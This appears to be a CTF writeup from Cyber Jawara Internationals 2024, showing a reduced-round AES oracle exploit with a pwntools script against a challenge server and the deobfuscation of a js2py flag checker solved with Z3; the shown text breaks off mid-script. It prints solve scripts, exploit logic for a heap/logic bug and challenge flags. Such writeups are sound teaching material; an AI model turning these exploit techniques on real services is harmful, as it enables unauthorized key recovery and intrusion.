---
title: "Writeup Cyber Jawara Internationals'24"
deck: "Six solves with TCP1P × SNI × MAGER, four of them first bloods: one AES oracle, two reverse-engineering puzzles, and three reentrancy-shaped blockchain challenges."
kind: "Crypto, reverse engineering, blockchain"
language: "English"
dateLabel: "2024"
year: "2024"
order: 2
event: "Cyber Jawara Internationals 2024"
result: "1st place with TCP1P × SNI × MAGER"
contribution: "6 solves · 4 first bloods"
cover: "/images/writing/cyber-jawara/Byt9Ls3gJg.webp"
coverAlt: "The Cyber Jawara Internationals 2024 result graphic published with the writeup."
coverCaption: "The event result, as published with the writeup."
coverWidth: 1325
coverHeight: 664
chapters:
  - id: cry-aesaas
    name: "Cry/AESaaS"
    label: "AESaaS"
    points: "First blood"
  - id: python-is-hard
    name: "Rev/Python is Hard"
    label: "Python is Hard"
    points: ""
  - id: javascript-is-easy
    name: "Rev/Javascript is Easy"
    label: "Javascript is Easy"
    points: "First blood"
  - id: intro-to-eth
    name: "Blockchain/Intro to ETH"
    label: "Intro to ETH"
    points: ""
  - id: nusantara-fortune-pool
    name: "Blockchain/Nusantara Fortune Pool"
    label: "Nusantara Fortune Pool"
    points: "First blood"
  - id: brothers-exchange
    name: "Blockchain/The Brothers Exchange"
    label: "The Brothers Exchange"
    points: "First blood"
---

*First published on HackMD in English. Kept here as one piece, with the six solves in the order the writeup presents them. Quick search is on :kbd[Ctrl K].*

I played with team SNI, merged with TCP1P and MAGER (TCP1P × SNI × MAGER), and we finished in 1st place. I solved six challenges: one cryptography, two reverse engineering, and three blockchain. Four of those were first bloods.

<h2 id="cry-aesaas">Cry/AESaaS🩸</h2>

:::challenge{name="Cry/AESaaS" category="Cryptography" points="-" solves="-" result="First blood" author="Wrth" solver="flab · TCP1P × SNI × MAGER" files="chall"}
The reset frees the round counter and plaintext buffer without nulling the pointers, while the round selector leaves `num_printed` unchanged on invalid input, giving a full 16-byte 1-round AES oracle.

Flag: CJ{a78bed0c9adf}
:::

In this challenge, we got a binary and connection information. Firstly, we will analyze the binary.

```cpp title="aes.c" note="intended-path" {52-54,74-75} collapse={1-22} annotations={53:"default breaks without updating num_printed, so 1 round still leaks all 16 bytes"} caption="Decompiled main loop from chall: both the round-setter bug and the UAF reset live here."
void __fastcall __noreturn main(int a1, char **a2, char **a3)
{
  __int64 v3; // rdx
  int choice; // [rsp+Ch] [rbp-44h] BYREF
  __int64 _plaintext[3]; // [rsp+10h] [rbp-40h] BYREF
  FILE *flag_stream; // [rsp+28h] [rbp-28h]
  int i; // [rsp+34h] [rbp-1Ch]
  char *plaintext; // [rsp+38h] [rbp-18h]
  void *number_round; // [rsp+40h] [rbp-10h]
  unsigned int num_printed; // [rsp+4Ch] [rbp-4h]

  setvbuf(stdin, 0LL, 2, 0LL);
  setvbuf(stdout, 0LL, 2, 0LL);
  setvbuf(stderr, 0LL, 2, 0LL);
  flag_stream = fopen("flag.txt", "r");
  if ( !flag_stream )
  {
    perror("Failed to open flag.txt");
    exit(0);
  }
  fread(&flag, 1uLL, 0x10uLL, flag_stream);
  fclose(flag_stream);
  num_printed = 16;
  ::number_round = 10;
  while ( 1 )
  {
    print_menu();
    printf("Enter choice: ");
    __isoc99_scanf("%d", &choice);
    getchar();
    switch ( choice )
    {
      case 1:
        number_round = malloc(0x10uLL);
        puts("4 Rounds (8 bytes output)");
        puts("7 Rounds (12 bytes output)");
        puts("10 Rounds (full 16 bytes output)");
        printf("Enter number of rounds: ");
        __isoc99_scanf("%d", number_round);
        getchar();
        switch ( *(_DWORD *)number_round )
        {
          case 4:
            num_printed = 8;
            break;
          case 7:
            num_printed = 12;
            break;
          case 10:
            num_printed = 16;
            break;
          default:
            puts("Invalid number of rounds");
            break;
        }
        break;
      case 2:
        plaintext = (char *)malloc(0x10uLL);
        printf("Enter plaintext: ");
        for ( i = 0; i <= 15; ++i )
          plaintext[i] = getchar();
        getchar();
        break;
      case 3:
        v3 = *((_QWORD *)plaintext + 1);
        _plaintext[0] = *(_QWORD *)plaintext;
        _plaintext[1] = v3;
        ::number_round = *(_DWORD *)number_round;
        encrypt((char *)_plaintext);
        printf("Encrypted: ");
        print_ct((unsigned __int8 *)_plaintext, num_printed);
        break;
      case 4:
        free(number_round);
        free(plaintext);
        ::number_round = 10;
        num_printed = 16;
        break;
      case 5:
        exit(0);
      default:
        puts("Invalid choice");
        break;
    }
  }
}
```

:::gotcha{title="The intended bug is a lifetime"}
`free(plaintext)` and `free(number_round)` in `case 4` return both chunks to tcache without nulling the pointers. `case 3` still trusts them on the next loop, so you can normally abuse the stale heap memory.
:::

### Analysis & Bug

The program has a menu with 5 choices:

1. Set the encryption round count; a small round count normally gives truncated output.
2. Input/Set plaintext (:math[16\ \text{bytes}]).
3. Encrypt the plaintext, printing `num_printed` bytes of ciphertext.
4. Reset data.
5. Exit.

The flag is read straight into the `flag` buffer (16 bytes) and used as the AES key, so the objective of the chall is to recover the key.

:::margin{id="intended-path" label="Intended path"}
The description hinted at pwn (`i believe crypto player must be all rounder`), pointing at `free()` on lines 75–76 of `aes.c`. The `switch` shortcut skips the heap trick completely.
:::

To recover the key on reduced-round AES, we can use [Merricx's aes-attack](https://github.com/Merricx/aes-attack). The catch is supposed to be that the ciphertext is truncated when rounds are small, so we have to find a way to leak all :math[16\ \text{bytes}]. We could do some pwn stuff because the description said `i believe crypto player must be all rounder`:ref[intended-path]. I think that was the intended way, but I managed to find an unintended way. *\* i'm sorry*

Look at menu 1. Valid choices are 4, 7, or 10, and each sets `num_printed`. Because of a logic mistake, passing any other integer writes to `*number_round` first, prints `"Invalid number of rounds"`, and leaves `num_printed` untouched. So if we set rounds to 10 and then set rounds to 1, `num_printed` stays 16 even though :mark[number_round is 1].

:::data{label="Menu option 1: round count vs. printed bytes"}
| Input round | Stored `*number_round` | `num_printed` | Effective oracle |
| --- | --- | --- | --- |
| 4 | 4 | 8 bytes | 4-round truncated |
| 7 | 7 | 12 bytes | 7-round truncated |
| 10 | 10 | 16 bytes | Full 10-round AES |
| 1 (after 10) | 1 | 16 bytes (stale) | Full 16-byte 1-round AES |

:::

:::hint{title="Hint: reducing 1-round AES to an S-Box DDT lookup"}
Encrypt two chosen plaintexts whose bytes differ at every position (`0` is not in `P1 ^ P2`), then invert the linear layers after `SubBytes`.
:::

:::spoiler{title="The one move"}
Call `set_round(10)` then `set_round(1)` (or skip `10` since `num_printed` starts at `16`), then encrypt two random 16-byte plaintexts with zero-free byte differences.
:::

:::theorem{title="1-Round AES Key Differential"}
For two 16-byte plaintexts :math[P_1, P_2] encrypted under the same 1-round AES key :math[K_0] (with final round key :math[K_1]), the ciphertext XOR difference eliminates :math[K_1] and isolates the S-Box output difference byte-by-byte.
:::

:::proof{title="Why K1 cancels"}
Because `MixColumns`, `ShiftRows`, and `AddRoundKey` are linear over :math[\mathbb{F}_2], XORing two ciphertexts cancels :math[K_1], and inverting the linear layer recovers the exact S-Box output difference:
:::

:::math
\text{InvShiftRows}\!\left(\text{InvMixColumns}(C_1 \oplus C_2)\right) = S(P_1 \oplus K_0) \oplus S(P_2 \oplus K_0)
:::

Once each byte's input difference :math[\Delta x_i = P_{1,i} \oplus P_{2,i}] and S-Box output difference are known, the Difference Distribution Table (`sbox_ddt`) narrows every byte of :math[K_0] to just a handful of candidates, and enumerating their Cartesian product recovers the key :flag[CJ{a78bed0c9adf}] directly.

### POC

```python title="solve.py" {73-74,91} collapse={1-14} annotations={74:"Two calls leave num_printed = 16 while *number_round = 1"} caption="1-round differential attack using Merricx's aes-attack helpers."
import random
from itertools import product

from aes import AES
from utils import *

from pwn import *

KEY = b"abcdefghijklmnopqrstuvwxyz"[:16]

# nc 68.183.177.211 18271
HOST = "68.183.177.211"
PORT = 18271

io = remote(HOST, PORT)

def set_round(n_round):
    io.sendlineafter(b'Enter choice: ', b'1')
    io.sendlineafter(b'Enter number of rounds: ', str(n_round).encode())

def encrypt(plaintext):
    io.sendlineafter(b'Enter choice: ', b'2')
    io.sendlineafter(b'Enter plaintext: ', plaintext)
    io.sendlineafter(b'Enter choice: ', b'3')
    io.recvuntil(b'Encrypted: ')
    return bytes.fromhex(io.recvline().strip().decode())

# Decryption check
def decrypt(ciphertext, key):
    aes = AES(key, 1)
    key_expand = aes._key_matrices
    state = bytes2matrix(ciphertext)
    add_round_key(state, key_expand[-1])
    inv_mix_columns(state)
    add_round_key(state, key_expand[-1])

    return aes.decrypt_block(matrix2bytes(state))

def inv_last_round(s):
    state = bytes2matrix(s)
    inv_mix_columns(state)
    inv_shift_rows(state)

    return matrix2bytes(state)

def generate_sbox_ddt():
    table = [[]] * 256
    for i in range(256):
        for j in range(256):
            diff_input = i ^ j
            diff_output = sbox[i] ^ sbox[j]

            if len(table[diff_input]) != 0:
                table[diff_input][diff_output].update(set([i, j]))
            else:
                table[diff_input] = [set() for _ in range(256)]
                table[diff_input][diff_output] = set([i, j])

    return table

# Generate 2 random plaintext and encrypt them
def generate_random_plaintext_ciphertext_pair():
    import string
    charset = string.ascii_letters + string.digits + string.punctuation
    charset = charset.encode()
    p1 = bytes([random.choice(charset) for _ in range(16)])
    p2 = bytes([random.choice(charset) for _ in range(16)])
    c1 = encrypt(p1)
    c2 = encrypt(p2)

    return (p1, p2), (c1, c2)

set_round(10)
set_round(1)

# Generate random known plaintext and its corresponding ciphertext
print("[+] Generate 2 random plaintext-ciphertext pairs")
plaintext, ciphertext = generate_random_plaintext_ciphertext_pair()

# Get plaintext differential and ciphertext differential
ptx_diff = xor(plaintext[0], plaintext[1])
ctx_diff = xor(ciphertext[0], ciphertext[1])

# If there's 0 byte in plaintext differential, key on that byte will hard to be recovered (there will be 256 byte possibilities)
if 0 in ptx_diff:
    print("[-] There's \\x00 in plaintext difference. Key recovery will take much longer time")
    exit()

# Apply InvShiftRows on ciphertext differential
# If FULL ROUND is used (MixColumns used on last round), we can also apply InvMixColumns before InvShiftRows
ctx_diff = inv_last_round(ctx_diff)

possible_key = []

sbox_ddt = generate_sbox_ddt()

# Perform differential against sbox
print("[+] Lookup possible byte using SBOX DDT...")
for i in range(16):
    possible_key.append([])
    possible_xy = sbox_ddt[ptx_diff[i]][ctx_diff[i]]
    for x in possible_xy:
        possible_key[i].append(x ^ plaintext[0][i])


print("[+] Enumerate remaining possible key...")
all_possible_key = product(*possible_key)

# Enumerate all remaining possible key and check if decryption results to equal plaintext
recovered_key = b''
for possible_key in all_possible_key:
    check = decrypt(ciphertext[0], bytes(possible_key))
    if check == plaintext[0]:
        recovered_key = bytes(possible_key)
        break

# Output
print('[+] Recovered Key:', recovered_key)
```

:::flag{label="Flag"}
CJ{a78bed0c9adf}
:::

<h2 id="python-is-hard">Rev/Python is Hard</h2>

:::challenge{name="Rev/Python is Hard" category="Reverse engineering" points="-" solves="-" result="Solved" author="ryuk" solver="flab · TCP1P × SNI × MAGER" files="chall.py"}
The Python file is obfuscated with `exec`, `zlib`, and `base64`; peeling those layers exposes a `js2py` bytecode tape checking packed 32-bit, 16-bit, and 8-bit chunks.

Flag: `CJ{javascript_is_easy_isn't_it_bc80c935}`
:::

We received a zip attachment containing a Python file. When examining the code, it appears to be simply obfuscated using `exec`, `zlib`, and `base64`. We can peel the layers until no `exec` remains, then inspect the inner `js2py` bytecode tape.

### Unpacking the Obfuscation

:::tabs{title="Obfuscated wrapper and unpacked js2py tape"}
```python title="unpack.py" wrap {3-5}
_ = lambda __: __import__("zlib").decompress(__import__("base64").b64decode(__[::-1]))
e = ((_)(b"==w5qmujH8/vvP//psFjc8JXcrl4tp5JlgeODd/4zdZKRuM/NKlLA4ChKgKUEAYQn06efJOCg4lQgCoTfTcJ/to+BLQY/vXHAgX7t7DhtNlk7J+53maxB4ciyq3ZFuUmwzByV63xkAFkg+PUh5/uzD1h4mq/KEsNJi7Ba2XJ8vLg76HJ5S/U6oCI+rnFHX0TFmerFOi1NE8DjdZ8EipJrOqmdH2kh2qi6o+JfZlSaHLhVFaZpau8X48kyKn4sS2T7ex1BOChbyXyueTHzWFsXc/LbQQUt+BIXycTcvyOxnR93da1PkK3lox7n/yWx5Nx7Cppbn2NcP3p7qXgOD7ydj..."))
while b"exec" in e:
    e = e.replace(b"exec", b"")
    e = eval(e.decode())
open("chall2.py", "wb").write(e)
```

```python title="chall2.py" wrap {21} annotations={21:"a.exe.tape packs inp with strides 4, 2, and 1, then validates 9 equations"}
import pyjsparser
from js2py.internals.space import Space
from js2py.internals import fill_space
from js2py.internals.byte_trans import ByteCodeGenerator
from js2py.internals.code import Code
from js2py.internals.simplex import *
from js2py.internals.opcodes import *

a = ByteCodeGenerator(Code(debug_mode=False))
s = Space()

a.exe.space = s
s.exe = a.exe

d = pyjsparser.parse("")

a.emit(d)

fill_space.fill_space(s, a)

a.exe.tape = [LOAD_UNDEFINED(), LOAD_STRING(input("Input flag: "),), STORE('inp',), POP(), LOAD_ARRAY(0,), STORE('a',), POP(), LOAD_ARRAY(0,), STORE('b',), POP(), LOAD_ARRAY(0,), STORE('c',), POP(), LOAD_ARRAY(0,), STORE('d',), POP(), LOAD_NUMBER(0.0,), STORE('i',), POP(), JUMP(3,), LABEL(1,), LOAD_NUMBER(4.0,), STORE_OP('i', '+'), POP(), LABEL(3,), LOAD('i',), LOAD_NUMBER(36.0,), BINARY_OP('<',), JUMP_IF_FALSE(2,), LOAD_NUMBER(0.0,), STORE('tmp',), POP(), LOAD_NUMBER(0.0,), STORE('j',), POP(), JUMP(6,), LABEL(4,), POSTFIX(1, -1, 'j'), POP(), LABEL(6,), LOAD('j',), LOAD_NUMBER(4.0,), BINARY_OP('<',), JUMP_IF_FALSE(5,), POP(), LOAD('inp',), LOAD('i',), LOAD('j',), BINARY_OP('+',), LOAD_N_TUPLE(1,), CALL_METHOD_DOT('charCodeAt',), LOAD('j',), LOAD_NUMBER(8.0,), BINARY_OP('*',), BINARY_OP('<<',), STORE_OP('tmp', '|'), JUMP(4,), LABEL(5,), POP(), LOAD('a',), LOAD('tmp',), LOAD_N_TUPLE(1,), CALL_METHOD_DOT('push',), JUMP(1,), LABEL(2,), LOAD_NUMBER(0.0,), STORE('i',), POP(), JUMP(9,), LABEL(7,), LOAD_NUMBER(2.0,), STORE_OP('i', '+'), POP(), LABEL(9,), LOAD('i',), LOAD_NUMBER(36.0,), BINARY_OP('<',), JUMP_IF_FALSE(8,), LOAD_NUMBER(0.0,), STORE('tmp',), POP(), LOAD_NUMBER(0.0,), STORE('j',), POP(), JUMP(12,), LABEL(10,), POSTFIX(1, -1, 'j'), POP(), LABEL(12,), LOAD('j',), LOAD_NUMBER(2.0,), BINARY_OP('<',), JUMP_IF_FALSE(11,), POP(), LOAD('inp',), LOAD('i',), LOAD('j',), BINARY_OP('+',), LOAD_N_TUPLE(1,), CALL_METHOD_DOT('charCodeAt',), LOAD('j',), LOAD_NUMBER(8.0,), BINARY_OP('*',), BINARY_OP('<<',), STORE_OP('tmp', '|'), JUMP(10,), LABEL(11,), POP(), LOAD('b',), LOAD('tmp',), LOAD_N_TUPLE(1,), CALL_METHOD_DOT('push',), JUMP(7,), LABEL(8,), LOAD_NUMBER(0.0,), STORE('i',), POP(), JUMP(15,), LABEL(13,), LOAD_NUMBER(1.0,), STORE_OP('i', '+'), POP(), LABEL(15,), LOAD('i',), LOAD_NUMBER(36.0,), BINARY_OP('<',), JUMP_IF_FALSE(14,), LOAD_NUMBER(0.0,), STORE('tmp',), POP(), LOAD_NUMBER(0.0,), STORE('j',), POP(), JUMP(18,), LABEL(16,), POSTFIX(1, -1, 'j'), POP(), LABEL(18,), LOAD('j',), LOAD_NUMBER(1.0,), BINARY_OP('<',), JUMP_IF_FALSE(17,), POP(), LOAD('inp',), LOAD('i',), LOAD('j',), BINARY_OP('+',), LOAD_N_TUPLE(1,), CALL_METHOD_DOT('charCodeAt',), LOAD('j',), LOAD_NUMBER(8.0,), BINARY_OP('*',), BINARY_OP('<<',), STORE_OP('tmp', '|'), JUMP(16,), LABEL(17,), POP(), LOAD('c',), LOAD('tmp',), LOAD_N_TUPLE(1,), CALL_METHOD_DOT('push',), JUMP(13,), LABEL(14,), LOAD('a',), LOAD_NUMBER(3.0,), LOAD_MEMBER(), LOAD('b',), LOAD_NUMBER(5.0,), LOAD_MEMBER(), LOAD('b',), LOAD_NUMBER(15.0,), LOAD_MEMBER(), BINARY_OP('+',), LOAD('c',), LOAD_NUMBER(12.0,), LOAD_MEMBER(), LOAD('c',), LOAD_NUMBER(5.0,), LOAD_MEMBER(), BINARY_OP('+',), LOAD('c',), LOAD_NUMBER(28.0,), LOAD_MEMBER(), BINARY_OP('-',), BINARY_OP('^',), LOAD('c',), LOAD_NUMBER(19.0,), LOAD_MEMBER(), BINARY_OP('^',), LOAD_NUMBER(1337.0,), BINARY_OP('^',), BINARY_OP('+',), LOAD_NUMBER(1634073638.0,), BINARY_OP('==',), JUMP_IF_FALSE_WITHOUT_POP(28,), POP(), LOAD('a',), LOAD_NUMBER(8.0,), LOAD_MEMBER(), LOAD('b',), LOAD_NUMBER(16.0,), LOAD_MEMBER(), LOAD('b',), LOAD_NUMBER(7.0,), LOAD_MEMBER(), BINARY_OP('^',), LOAD('c',), LOAD_NUMBER(2.0,), LOAD_MEMBER(), LOAD('c',), LOAD_NUMBER(33.0,), LOAD_MEMBER(), BINARY_OP('+',), LOAD('c',), LOAD_NUMBER(22.0,), LOAD_MEMBER(), BINARY_OP('+',), LOAD('c',), LOAD_NUMBER(8.0,), LOAD_MEMBER(), BINARY_OP('+',), LOAD_NUMBER(1337.0,), BINARY_OP('-',), BINARY_OP('^',), LOAD_NUMBER(892560024.0,), UNARY_OP('-',), BINARY_OP('==',), BINARY_OP('^',), LABEL(28,), JUMP_IF_FALSE_WITHOUT_POP(27,), POP(), LOAD('a',), LOAD_NUMBER(2.0,), LOAD_MEMBER(), LOAD('b',), LOAD_NUMBER(10.0,), LOAD_MEMBER(), LOAD('b',), LOAD_NUMBER(2.0,), LOAD_MEMBER(), BINARY_OP('+',), LOAD('c',), LOAD_NUMBER(3.0,), LOAD_MEMBER(), LOAD('c',), LOAD_NUMBER(20.0,), LOAD_MEMBER(), BINARY_OP('+',), BINARY_OP('^',), LOAD('c',), LOAD_NUMBER(7.0,), LOAD_MEMBER(), LOAD('c',), LOAD_NUMBER(25.0,), LOAD_MEMBER(), BINARY_OP('-',), LOAD_NUMBER(1337.0,), BINARY_OP('+',), BINARY_OP('^',), BINARY_OP('+',), LOAD_NUMBER(1767917691.0,), BINARY_OP('==',), LABEL(27,), JUMP_IF_FALSE_WITHOUT_POP(26,), POP(), LOAD('a',), LOAD_NUMBER(5.0,), LOAD_MEMBER(), LOAD('b',), LOAD_NUMBER(14.0,), LOAD_MEMBER(), LOAD('b',), LOAD_NUMBER(13.0,), LOAD_MEMBER(), BINARY_OP('-',), LOAD('c',), LOAD_NUMBER(10.0,), LOAD_MEMBER(), BINARY_OP('+',), LOAD('c',), LOAD_NUMBER(11.0,), LOAD_MEMBER(), LOAD('c',), LOAD_NUMBER(29.0,), LOAD_MEMBER(), BINARY_OP('-',), BINARY_OP('^',), LOAD('c',), LOAD_NUMBER(13.0,), LOAD_MEMBER(), LOAD_NUMBER(1337.0,), BINARY_OP('+',), BINARY_OP('^',), BINARY_OP('+',), LOAD_NUMBER(1948741702.0,), BINARY_OP('==',), LABEL(26,), JUMP_IF_FALSE_WITHOUT_POP(25,), POP(), LOAD('a',), LOAD_NUMBER(4.0,), LOAD_MEMBER(), LOAD('b',), LOAD_NUMBER(4.0,), LOAD_MEMBER(), LOAD('b',), LOAD_NUMBER(17.0,), LOAD_MEMBER(), BINARY_OP('-',), LOAD('c',), LOAD_NUMBER(1.0,), LOAD_MEMBER(), BINARY_OP('+',), LOAD('c',), LOAD_NUMBER(16.0,), LOAD_MEMBER(), LOAD('c',), LOAD_NUMBER(27.0,), LOAD_MEMBER(), BINARY_OP('-',), LOAD('c',), LOAD_NUMBER(26.0,), LOAD_MEMBER(), BINARY_OP('-',), BINARY_OP('^',), LOAD_NUMBER(1337.0,), BINARY_OP('^',), BINARY_OP('+',), LOAD_NUMBER(1767849594.0,), BINARY_OP('==',), LABEL(25,), JUMP_IF_FALSE_WITHOUT_POP(24,), POP(), LOAD('a',), LOAD_NUMBER(1.0,), LOAD_MEMBER(), LOAD('b',), LOAD_NUMBER(6.0,), LOAD_MEMBER(), LOAD('b',), LOAD_NUMBER(12.0,), LOAD_MEMBER(), BINARY_OP('-',), LOAD('c',), LOAD_NUMBER(18.0,), LOAD_MEMBER(), BINARY_OP('+',), LOAD('c',), LOAD_NUMBER(4.0,), LOAD_MEMBER(), LOAD('c',), LOAD_NUMBER(17.0,), LOAD_MEMBER(), BINARY_OP('-',), BINARY_OP('^',), LOAD('c',), LOAD_NUMBER(23.0,), LOAD_MEMBER(), BINARY_OP('^',), LOAD_NUMBER(1337.0,), BINARY_OP('^',), BINARY_OP('-',), LOAD_NUMBER(1769100975.0,), BINARY_OP('==',), LABEL(24,), JUMP_IF_FALSE_WITHOUT_POP(23,), POP(), LOAD('a',), LOAD_NUMBER(0.0,), LOAD_MEMBER(), LOAD('b',), LOAD_NUMBER(0.0,), LOAD_MEMBER(), LOAD('b',), LOAD_NUMBER(1.0,), LOAD_MEMBER(), LOAD('c',), LOAD_NUMBER(9.0,), LOAD_MEMBER(), BINARY_OP('-',), BINARY_OP('^',), LOAD('c',), LOAD_NUMBER(21.0,), LOAD_MEMBER(), LOAD('c',), LOAD_NUMBER(30.0,), LOAD_MEMBER(), BINARY_OP('-',), LOAD('c',), LOAD_NUMBER(32.0,), LOAD_MEMBER(), BINARY_OP('+',), LOAD_NUMBER(1337.0,), BINARY_OP('+',), BINARY_OP('^',), LOAD_NUMBER(1635149008.0,), BINARY_OP('==',), BINARY_OP('^',), LABEL(23,), JUMP_IF_FALSE_WITHOUT_POP(22,), POP(), LOAD('a',), LOAD_NUMBER(6.0,), LOAD_MEMBER(), LOAD('b',), LOAD_NUMBER(8.0,), LOAD_MEMBER(), LOAD('b',), LOAD_NUMBER(9.0,), LOAD_MEMBER(), BINARY_OP('-',), LOAD('c',), LOAD_NUMBER(31.0,), LOAD_MEMBER(), LOAD('c',), LOAD_NUMBER(14.0,), LOAD_MEMBER(), BINARY_OP('-',), LOAD('c',), LOAD_NUMBER(6.0,), LOAD_MEMBER(), BINARY_OP('-',), LOAD('c',), LOAD_NUMBER(35.0,), LOAD_MEMBER(), BINARY_OP('-',), LOAD_NUMBER(1337.0,), BINARY_OP('-',), BINARY_OP('^',), BINARY_OP('+',), LOAD_NUMBER(1601459038.0,), BINARY_OP('==',), LABEL(22,), JUMP_IF_FALSE_WITHOUT_POP(21,), POP(), LOAD('a',), LOAD_NUMBER(7.0,), LOAD_MEMBER(), LOAD('b',), LOAD_NUMBER(3.0,), LOAD_MEMBER(), LOAD('b',), LOAD_NUMBER(11.0,), LOAD_MEMBER(), BINARY_OP('-',), LOAD('c',), LOAD_NUMBER(15.0,), LOAD_MEMBER(), BINARY_OP('-',), LOAD('c',), LOAD_NUMBER(0.0,), LOAD_MEMBER(), BINARY_OP('+',), LOAD('c',), LOAD_NUMBER(24.0,), LOAD_MEMBER(), BINARY_OP('-',), LOAD('c',), LOAD_NUMBER(34.0,), LOAD_MEMBER(), LOAD_NUMBER(1337.0,), BINARY_OP('-',), BINARY_OP('^',), BINARY_OP('+',), LOAD_NUMBER(809005425.0,), BINARY_OP('==',), LABEL(21,), JUMP_IF_FALSE(19,), POP(), LOAD('console',), LOAD_STRING('congrats',), LOAD_N_TUPLE(1,), CALL_METHOD_DOT('log',), JUMP(20,), LABEL(19,), POP(), LOAD('console',), LOAD_STRING('failed',), LOAD_N_TUPLE(1,), CALL_METHOD_DOT('log',), LABEL(20,)]
a.exe.compile()
a.exe.run(a.exe.space.GlobalObj)
```
:::

If we look at that, we see a bunch of bytecode from the `js2py` module, a JavaScript translator and interpreter written in Python. Running it reads an input and prints `congrats` or `failed`, so this is a flag checker.

:::data{label="Input packing arrays (36-byte input)"}
| Array | Loop stride | Packing width | Length |
| --- | --- | --- | --- |
| `a` | 4 | 32-bit little-endian | 9 ints |
| `b` | 2 | 16-bit little-endian | 18 ints |
| `c` | 1 | 8-bit ASCII char code | 36 ints |

:::

As usual, when we find readable bytecode and it is small, we send it to ChatGPT first.

:::gotcha{title="Why the AI translation failed Z3"}
The bytecode evaluates expressions on an operand stack, so `^` and `+`/`-` group in stack-pop order. ChatGPT flattened the parentheses, dropped `==` on checks 2–9, and produced an `unsat` Z3 model, so I had to reverse the stack order manually.
:::

### Decompiling the Bytecode

:::tabs{title="AI output vs. manual stack recovery"}
```javascript title="chatgpt-broken.js" collapse={1-35} del={38-46} caption="First translation: missing equality checks and wrong operator precedence."
function main() {
    let inp = prompt("Input flag:");
    let a = [];
    let b = [];
    let c = [];
    let d = [];
    let i = 0;

    // First loop with step of 4
    for (i = 0; i < 36; i += 4) {
        let tmp = 0;
        for (let j = 0; j < 4; j++) {
            tmp |= inp.charCodeAt(i + j) << (j * 8);
        }
        a.push(tmp);
    }

    // Second loop with step of 2
    for (i = 0; i < 36; i += 2) {
        let tmp = 0;
        for (let j = 0; j < 2; j++) {
            tmp |= inp.charCodeAt(i + j) << (j * 8);
        }
        b.push(tmp);
    }

    // Third loop with step of 1
    for (i = 0; i < 36; i += 1) {
        let tmp = 0;
        for (let j = 0; j < 1; j++) {
            tmp |= inp.charCodeAt(i + j) << (j * 8);
        }
        c.push(tmp);
    }

    // Condition checks
    let result = (
        a[3] + b[5] + b[15] + c[12] + c[5] + c[28] - c[19] ^ 1337 == 1634073638 &&
        (a[8] ^ b[16] ^ b[7] + c[2] + c[33] + c[22] + c[8] - 1337 ^ -892560024) &&
        a[2] + b[10] + b[2] ^ c[3] + c[20] ^ c[7] - c[25] + 1337 ^ 1767917691 &&
        a[5] - b[14] - b[13] + c[10] + c[11] - c[29] ^ c[13] + 1337 ^ 1948741702 &&
        a[4] - b[4] + b[17] - c[1] + c[16] - c[27] - c[26] ^ 1337 ^ 1767849594 &&
        a[1] - b[6] - b[12] + c[18] + c[4] - c[17] ^ c[23] ^ 1337 - 1769100975 &&
        a[0] - b[0] - b[1] - c[9] ^ c[21] - c[30] + c[32] + 1337 ^ 1635149008 &&
        (a[6] - b[8] - b[9] - c[31] - c[14] - c[6] - c[35] - 1337 ^ 1601459038) &&
        (a[7] - b[3] - b[11] - c[15] - c[0] + c[24] - c[34] - 1337 ^ 809005425)
    );

    // Output result
    if (result) {
        console.log("congrats");
    } else {
        console.log("failed");
    }
}

main();
```

```javascript title="reversed.js" collapse={1-35} ins={38,40,50} annotations={40:"Notice a[8] and a[0] sit on the RHS via BINARY_OP('^')"} caption="Manual stack recovery from the js2py opcodes."
let inp = undefined;
inp = prompt("Input flag: ");

let a = [];
let b = [];
let c = [];
let i = 0;

// First loop: Process input in groups of 4 characters
for (i = 0; i < 36; i += 4) {
    let tmp = 0;
    for (let j = 0; j < 4; j++) {
        tmp |= (inp.charCodeAt(i + j) << (j * 8));
    }
    a.push(tmp);
}

// Second loop: Process input in groups of 2 characters
for (i = 0; i < 36; i += 2) {
    let tmp = 0;
    for (let j = 0; j < 2; j++) {
        tmp |= (inp.charCodeAt(i + j) << (j * 8));
    }
    b.push(tmp);
}

// Third loop: Process input one character at a time
for (i = 0; i < 36; i += 1) {
    let tmp = 0;
    for (let j = 0; j < 1; j++) {
        tmp |= (inp.charCodeAt(i + j) << (j * 8));
    }
    c.push(tmp);
}

if (
    // Check 1
    (a[3] + ((((b[5] + b[15]) ^ (c[12] + c[5] - c[28])) ^ c[19]) ^ 1337)) == 1634073638 &&
    // Check 2
    (b[16] ^ b[7]) ^ (c[2] + c[33] + c[22] + c[8] - 1337) == -892560024 ^ a[8] &&
    // Check 3
    a[2] + (((b[10] + b[2]) ^ (c[3] + c[20])) ^ (c[7] - c[25] + 1337)) == 1767917691 &&
    // Check 4
    a[5] + (((b[14] - b[13] + c[10]) ^ (c[11] - c[29])) ^ (c[13] + 1337)) == 1948741702 &&
    // Check 5
    a[4] + (((b[4] - b[17] + c[1]) ^ (c[16] - c[27] - c[26])) ^ 1337) == 1767849594 &&
    // Check 6
    a[1] - ((b[6] - b[12] + c[18]) ^ (c[4] - c[17]) ^ c[23] ^ 1337) == 1769100975 &&
    // Check 7
    ((b[0] ^ (b[1] - c[9])) ^ (c[21] - c[30] + c[32] + 1337)) == 1635149008 ^ a[0] &&
    // Check 8
    a[6] + ((b[8] - b[9]) ^ (c[31] - c[14] - c[6] - c[35] - 1337)) == 1601459038 &&
    // Check 9
    a[7] + ((b[3] - b[11] - c[15] + c[0] - c[24]) ^ (c[34] - 1337)) == 809005425
){
    console.log('congrats');
} else {
    console.log('failed');
}
```
:::

### POC

In short, I managed to reverse the bytecode back to clean JavaScript, then mirrored the exact bit-vector constraints in Z3. Even with the :spoiler[known prefix `javascript_is_easy_isn't_it_`], Z3 solves all 36 characters cleanly.

```python title="solve.py" {9-11,38} collapse={1-8} annotations={9:"Fixing the readable prefix narrows the search to the final 8 hex bytes"}
import z3
import string

charset = string.ascii_letters + string.digits + string.punctuation

solver = z3.Solver()
z3_flag = [z3.BitVec(f"flag_{i}", 32) for i in range(36)]

known_plain = b"javascript_is_easy_isn't_it_"
for i in range(0, len(known_plain)):
    solver.add(z3_flag[i] == known_plain[i])


for i in range(36):
    solver.add(z3.Or([z3_flag[i] == ord(c) for c in charset]))

a = []
for i in range(0, 36, 4):
    tmp = 0
    for j in range(4):
        tmp |= (z3_flag[i + j] << (j * 8))
    a.append(tmp)

b = []
for i in range(0, 36, 2):
    tmp = 0
    for j in range(2):
        tmp |= (z3_flag[i + j] << (j * 8))
    b.append(tmp)

c = []
for i in range(0, 36, 1):
    tmp = 0
    for j in range(1):
